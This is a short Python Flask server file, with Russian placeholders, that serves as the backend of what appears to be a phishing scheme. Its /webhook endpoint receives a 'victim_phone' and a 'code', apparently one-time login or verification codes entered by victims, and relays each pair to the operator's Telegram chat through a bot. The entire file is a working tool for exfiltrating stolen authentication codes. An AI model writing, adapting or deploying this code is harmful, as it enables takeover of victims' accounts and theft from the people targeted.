from flask import Flask, request
import asyncio
import os
from aiogram import Bot

TELEGRAM_BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "ВСТАВЬТЕ_ТОКЕН")
YOUR_CHAT_ID = int(os.environ.get("YOUR_CHAT_ID", "ВСТАВЬТЕ_ID"))

app = Flask(__name__)
bot = Bot(token=TELEGRAM_BOT_TOKEN)

@app.route('/webhook', methods=['POST'])
def webhook():
    data = request.json or {}
    code = data.get('code', '')
    phone = data.get('victim_phone', '')
    if code:
        asyncio.run(bot.send_message(YOUR_CHAT_ID, f"🔥 Новый код!\nНомер: {phone}\nКод: {code}"))
    return {"status": "ok"}

@app.route('/', methods=['GET'])
def home():
    return "Server is running"

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
